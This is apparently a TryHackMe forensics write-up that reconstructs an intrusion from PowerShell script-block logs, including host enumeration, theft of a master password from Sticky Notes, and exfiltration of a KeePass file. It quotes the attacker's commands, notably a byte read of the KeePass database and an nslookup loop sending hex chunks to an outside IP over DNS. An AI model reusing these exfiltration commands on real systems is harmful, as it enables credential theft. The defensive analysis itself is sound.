# ⚡ PowerShell Logs

## 1. Overview

`powershell.evtx` from Julianne's workstation records every script block the attacker ran. Converted to JSON with `evtx2json` and queried with `jq`, it reads as a transcript of the intrusion: recon, tool download, host enumeration, the Sticky Notes database, the KeePass database and the start of the exfiltration.

This stage follows that transcript in order.

---

## 2. Lab Objective

* Read the PowerShell operational log and identify the session behind it.
* Reconstruct the commands the attacker ran and why.
* Locate the file that was taken and the tool used to read it.
* Identify how the data left the workstation.

---

## 3. The Log and How It Was Read

Every record shown is Event ID **4104** on `Microsoft-Windows-PowerShell/Operational`, `Level: Verbose`, host `OL-WKSTN-5693`, user `OL-WKSTN-5693\j.westcott`, SID `S-1-5-21-3258834958-2458682484-3394967329-1002`.

Event 4104 is script block logging: it stores the code that ran in `ScriptBlockText`, whether it was typed at a console or executed by a hidden process. That is why the whole intrusion is readable here instead of being a list of process starts.

---

## 4. The Session Behind the Log

![The C2 loop and the first commands in the log](./powershell-4104-c2-beacon-loop-script-block.jpg)

One record's `ContextInfo` block carries the host process command line:

```
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -windowstyle hidden -enc aQBlAHgAIAAo...
```

That is the same `-nop -windowstyle hidden -enc` string as the shortcut arguments in the previous stage, so the process writing these script blocks is the one the LNK launched. The attacker never opened a console on the desktop; the session is the beacon.

---

## 5. Initial Reconnaissance

The first blocks are the handler checking where it landed.

![whoami](./powershell-4104-whoami-and-pwd.jpg)

`whoami` confirms the account, and `pwd` confirms the working directory.

![cd to C:\](./powershell-4104-cd-c-root.jpg)

![cd into the user profile](./powershell-4104-cd-user-profile-j-westcott.jpg)

![process listing](./powershell-4104-process-listing.jpg)

Moving to `C:\`, then into the user profile, then a process listing: the ordinary first minute of an interactive intrusion.

---

## 6. Tool Download: Seatbelt

![Seatbelt project page in the log](./powershell-4104-seatbelt-github-download.jpg)

![iwr to place sb.exe](./powershell-4104-invoke-webrequest-sb-exe.jpg)

The attacker pulled Seatbelt, a host enumeration tool, and wrote it to disk with `Invoke-WebRequest` as `sb.exe`.

![changing into Music](./powershell-4104-cd-music-directory.jpg)

---

## 7. Host Enumeration

Seatbelt was run four ways, each producing a different view of the host.

![sb.exe all](./powershell-4104-seatbelt-sb-all.jpg)

![sb.exe system](./powershell-4104-seatbelt-sb-system.jpg)

![sb.exe -group=all](./powershell-4104-seatbelt-group-all.jpg)

![Seatbelt.exe -group=user](./powershell-4104-seatbelt-group-user.jpg)

`all`, `system`, `-group=all` and `-group=user` cover the machine, the operating system, every group and the user context. The output is what the C2 later carries away in the large POST bodies in the next stage.

---

## 8. Locating the KeePass Database

![ls against the KeePass file path](./powershell-4104-kdbx-file-listing.jpg)

![the same record with its timestamp](./powershell-4104-kdbx-listing-with-timestamp.jpg)

The attacker goes straight at `C:\Users\j.westcott\Documents\protected_data.kdbx`, which he had already seen in a directory listing. The timestamped view puts this at 17:19:06, record 646.

He does not read it yet. He leaves it and walks into AppData instead.

---

## 9. The Sticky Notes Database

![cd ..\AppData](./powershell-4104-cd-appdata.jpg)

![ls Local](./powershell-4104-list-local-appdata.jpg)

![ls Local\Packages](./powershell-4104-list-local-packages.jpg)

![cd ..](./powershell-4104-cd-parent-directory.jpg)

![the Sticky Notes package folder](./powershell-4104-stickynotes-package-folder.jpg)

The path is the UWP package for Microsoft Sticky Notes. Notes are stored in a SQLite database called `plum.sqlite` inside the package's `LocalState` folder.

![downloading sq3](./powershell-4104-download-sq3-exe.jpg)

![sq3 against plum.sqlite](./powershell-4104-sq3-select-note-table.jpg)

![the sq3 record with its timestamp and the engine error](./powershell-4104-sq3-select-with-ie-engine-error.jpg)

`sq3.exe` is fetched and pointed at `plum.sqlite` with `SELECT * from NOTE limit 100`. This is the pivot of the whole intrusion: the notes database is where the next password comes from.

The same screenshot carries a `ContextInfo` message with `Severity: Warning` and `CommandName: Invoke-WebRequest`:

```
The response content cannot be parsed because the Internet Explorer engine is not available, or Internet Explorer's first-launch configuration is not complete. Specify the UseBasicParsing parameter and try again.
FullyQualifiedErrorId = WebCmdletIEDomNotSupportedException,Microsoft.PowerShell.Commands.InvokeWebRequestCommand
```

An `Invoke-WebRequest` call failed for want of `-UseBasicParsing`. The stager captured in the network stage uses `-UseBasicParsing` on every call, which fits an operator who hit this error and adjusted.

One second after the `sq3` block was logged at 17:25:38, the beacon posted a 1522-byte body. Decoded, that body is a Sticky Notes record whose first line carries the note id, the text `Master Password` and the value itself. The note labelled Master Password is what let the database open, and the KeePassXC screen in the next stage confirms it.

---

## 10. Reading the KeePass Database

![the KeePass read with a full path](./powershell-4104-readallbytes-protected-data-kdbx.jpg)

![the same read with the relative name and its timestamp](./powershell-4104-kdbx-read-relative-path-with-timestamp.jpg)

```powershell
$file='protected_data.kdbx'; $destination = "167.71.211.113"; $bytes = [System.IO.File]::ReadAllBytes($file)
```

The file is read into memory as bytes, with a destination address set in the same block. The read is record 741 at 17:26:10; record 742 at 17:31:48 is the following error block.

Nothing in this stage shows how the bytes left the host. That is the DNS loop below and the packet capture in the next stage.

---

## 11. The DNS Exfiltration Loop

![the nslookup loop in the log](./powershell-4104-nslookup-dns-exfiltration-loop.jpg)

The hex string is split into fixed size chunks and each one is sent as an A query:

```powershell
nslookup -q=A "$line.bpakcaging.xyz" $destination
```

with `$destination = "167.71.211.113"`, the address the payload host resolved to. The loop ends each pass with `echo 'Done'`.

Chunking the file into DNS labels keeps the transfer inside a protocol that almost every network allows out.

---

## 12. Records With a Timestamp

Only some screenshots show a record's own `Timestamp`. Those are:

| RecordID | Timestamp | ScriptBlockText as shown |
| --- | --- | --- |
| 645 | 2023-01-13 17:18:15 | `{ Set-StrictMode -Version 1; $_.OriginInfo }` |
| 646 | 2023-01-13 17:19:06 | `ls C:\Users\j.westcott\Documents\protected_data.kdbx;pwd;` |
| 723 | 2023-01-13 17:24:13 | shown, not expanded in the screenshot |
| 724 | 2023-01-13 17:25:38 | `\Music\sq3.exe .\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite ".\SELECT * from NOTE limit 100;"` |
| 741 | 2023-01-13 17:26:10 | `$file='protected_data.kdbx'; $destination = "167.71.211.113"; $bytes = [System.IO.File]::ReadAllBytes($file);pwd;` |
| 742 | 2023-01-13 17:31:48 | `{ Set-StrictMode -Version 1; $_.PSMessageDetails }` |

The remaining blocks are described in the order the investigation reads them, because their screenshots do not show a timestamp.

The desktop clock in the corner of the VM screenshots reads Sat Nov 7 or Sun Nov 8 and matches none of these dates, so it is not used anywhere in this writeup.

---

## 13. Findings

| Question | Answer |
| --- | --- |
| Enumeration tool downloaded | Seatbelt, saved as `sb.exe` and run four ways |
| File accessed with `sq3.exe` | `C:\\Users\\j.westcott\\AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite` |
| Software that uses that file | Microsoft Sticky Notes |
| Exfiltrated file name | `protected_data.kdbx` |
| Encoding used for exfiltration | hex, one chunk per DNS query |
| Exfiltration tool | `nslookup`, driven in a PowerShell loop |

---

## 14. What the Evidence Does Not Show

* A `Timestamp` for most of the command blocks.
* The full text of every script block, since the screenshots show part of a long JSON list.
* Who typed the commands. The log attributes the session to `j.westcott`, but the session was started by the shortcut, not by her.
* What `sb.exe` wrote to disk, beyond what appears on screen.

---

## 15. Key Takeaways

* Script block logging turns a silent intrusion into a readable transcript, including code run by a hidden process.
* The attacker's first move was to read the user's notes, not their documents: a password manager holds the passwords, but people leave hints in notes.
* A relative file name and a raw byte read are enough to stage a file for exfiltration, with no archive and no staging directory.
* Enumeration tools are public, signed binaries, so file reputation alone will not flag them.

---

## 16. Lab Environment

* **Platform:** TryHackMe
* **Analysis Tools:** `evtx2json`, `jq`
* **Artefact:** `powershell.evtx`
* **Focus:** PowerShell operational log analysis and attacker command reconstruction

---

## 17. Disclaimer

This project was conducted in a controlled cybersecurity learning environment for educational and defensive security analysis purposes.
